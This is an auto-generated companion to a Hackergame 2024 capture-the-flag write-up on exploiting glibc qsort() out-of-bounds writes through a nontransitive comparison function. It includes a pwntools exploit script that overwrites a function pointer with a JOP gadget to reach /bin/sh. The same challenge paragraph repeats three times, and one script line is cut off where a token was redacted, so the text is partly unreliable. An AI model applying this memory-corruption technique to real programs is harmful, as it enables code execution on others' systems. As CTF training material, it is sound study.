# 我们的快排確有問題

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9D1AC7C6C256B441`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: official/我们的快排確有問題/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/official/我们的快排確有問題/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

题目分类：binary 题目分值：250 不愿意接受 glibc qsort() 的同学，不用来填写（GPA），你们不会受到任何處分！ 点击下载题目附件 附件运行不起来？可能是 glibc 版本的问题！使用 patchelf --replace-needed libc.so.6 ./libc-2.31.so ./sort_ur_jipei && patchelf --set-interpreter ./ld-2.31.so ./sort_ur_jipei 试试。 你需要运行 /1w4tch 来获得 flag。 你可以通过 nc {target_ip} 31341 来连接，或者点击下面的「打开/下载题目」按钮通过网页终端与远程交互。 如果你不知道 nc 是什么，或者在使用上面的命令时遇到了困难，可以参考我们编写的 萌新入门手册：如何使用 nc/ncat？ 打开/下载题目

## Concept

题目分类：binary 题目分值：250 不愿意接受 glibc qsort() 的同学，不用来填写（GPA），你们不会受到任何處分！ 点击下载题目附件 附件运行不起来？可能是 glibc 版本的问题！使用 patchelf --replace-needed libc.so.6 ./libc-2.31.so ./sort_ur_jipei && patchelf --set-interpreter ./ld-2.31.so ./sort_ur_jipei 试试。 你需要运行 /1w4tch 来获得 flag。 你可以通过 nc {target_ip} 31341 来连接，或者点击下面的「打开/下载题目」按钮通过网页终端与远程交互。 如果你不知道 nc 是什么，或者在使用上面的命令时遇到了困难，可以参考我们编写的 萌新入门手册：如何使用 nc/ncat？ 打开/下载题目

## Objective

Reproduce the documented solution for 我们的快排確有問題 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 题解
- 题解 (command 2)
- 题解 (command 3)

## Tools

netcat, python, pwntools

## Phases

### analysis: 题解

本题的 idea 和文案设计是 @taoky 提供的。我做了实现。 题目提供了源码，主要逻辑都在 main 函数中，调用 GLIBC 里的 qsort 进行了两次排序。从源码来看不存在明显的漏洞 ~~（希望如此）~~，尽管有一个危险的函数指针，但是在内存中被放在排序数组之前，看起来很难篡改： 通过搜索、测试或者~~阅读 GLIBC 源码~~等不同方法都能很快地找到漏洞： 1. 注意到排序函数 whos_jipiei_is_better 非常奇怪，例如传入 a=1.0 和 b=4.3 就会得到 a<b 且 b<a 的结果，即这是一个非对称也非传递的比较函数。很多情况下非传递的比较函数会影响排序算法的正确性，因此怀疑 GLIBC 的 qsort 函数在这种情况下存在越界行为，可以在网上搜索得到 For the algorithm lovers: Nontransitive comparison functions lead to out-of-bounds read & write in glibc's qsort() 这篇来自 Qualys 的高质量 Write-Up。进行简单阅读后可以

```c
struct {
        int (*sort_func)(const void *const, const void *const);
        double temp_sort_array[MAX_STU_NUM];
} gms;
```

### analysis: 题解 (command 2)

本题的 idea 和文案设计是 @taoky 提供的。我做了实现。 题目提供了源码，主要逻辑都在 main 函数中，调用 GLIBC 里的 qsort 进行了两次排序。从源码来看不存在明显的漏洞 ~~（希望如此）~~，尽管有一个危险的函数指针，但是在内存中被放在排序数组之前，看起来很难篡改： 通过搜索、测试或者~~阅读 GLIBC 源码~~等不同方法都能很快地找到漏洞： 1. 注意到排序函数 whos_jipiei_is_better 非常奇怪，例如传入 a=1.0 和 b=4.3 就会得到 a<b 且 b<a 的结果，即这是一个非对称也非传递的比较函数。很多情况下非传递的比较函数会影响排序算法的正确性，因此怀疑 GLIBC 的 qsort 函数在这种情况下存在越界行为，可以在网上搜索得到 For the algorithm lovers: Nontransitive comparison functions lead to out-of-bounds read & write in glibc's qsort() 这篇来自 Qualys 的高质量 Write-Up。进行简单阅读后可以

```c
void
_quicksort (void *const pbase, size_t total_elems, size_t size,
            __compar_d_fn_t cmp, void *arg)
{
  char *base_ptr = (char *) pbase;

    // ...

    char *tmp_ptr = base_ptr;

    // ...

    for (run_ptr = tmp_ptr + size; run_ptr <= thresh; run_ptr += size)
      if ((*cmp) ((void *) run_ptr, (void *) tmp_ptr, arg) < 0)
        tmp_ptr = run_ptr;

    if (tmp_ptr != base_ptr)
      SWAP (tmp_ptr, base_ptr, size);

    run_ptr = base_ptr + size;
    while ((run_ptr += size) <= end_ptr)
      {
        tmp_ptr = run_ptr - size;
        while ((*cmp) ((void *) run_ptr, (void *) tmp_ptr, arg) < 0)
          tmp_ptr -= size;

      }

}
```

### analysis: 题解 (command 3)

本题的 idea 和文案设计是 @taoky 提供的。我做了实现。 题目提供了源码，主要逻辑都在 main 函数中，调用 GLIBC 里的 qsort 进行了两次排序。从源码来看不存在明显的漏洞 ~~（希望如此）~~，尽管有一个危险的函数指针，但是在内存中被放在排序数组之前，看起来很难篡改： 通过搜索、测试或者~~阅读 GLIBC 源码~~等不同方法都能很快地找到漏洞： 1. 注意到排序函数 whos_jipiei_is_better 非常奇怪，例如传入 a=1.0 和 b=4.3 就会得到 a<b 且 b<a 的结果，即这是一个非对称也非传递的比较函数。很多情况下非传递的比较函数会影响排序算法的正确性，因此怀疑 GLIBC 的 qsort 函数在这种情况下存在越界行为，可以在网上搜索得到 For the algorithm lovers: Nontransitive comparison functions lead to out-of-bounds read & write in glibc's qsort() 这篇来自 Qualys 的高质量 Write-Up。进行简单阅读后可以

```python
#!/usr/bin/env python3
# 傳自我的馬克布克

from pwn import *

context.log_level = "info"
context.arch = "amd64"

io = remote("{target_ip}", 31341)

JOP_gadget = 0x4011DD
GET_my_hwatch_addr = 0x401201

io.recvline()
io.sendline(input("Input your token: <REDACTED_SECRET>

def i64tof64(int_value):
    bytes_value = struct.pack("<Q", int_value)
    double_value = struct.unpack("<d", bytes_value)[0]
    return double_value

def f64toi64(double_value):
    bytes_value = struct.pack("<d", double_value)
    int_value = struct.unpack("<Q", bytes_value)[0]
    return int_value

io.recvuntil(":\n".encode())
io.sendline(str(0x100).encode())

stu_list = [4.3 for i in range(0x100)]
stu_list[0x10] = i64tof64(JOP_gadget)

io.recvuntil(":\n".encode())
for i in stu_list:
    io.sendline(str(i).encode())

io.recvuntil(b"...\n")
io.sendline(str(i64tof64(GET_my_hwatch_addr)).encode())
for _ in range(0x100 - 1):
    io.sendline(str(i64tof64(u64(b"/bin/sh\x00"))).encode())

io.interactive()
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `official/我们的快排確有問題/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/official/我们的快排確有問題/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
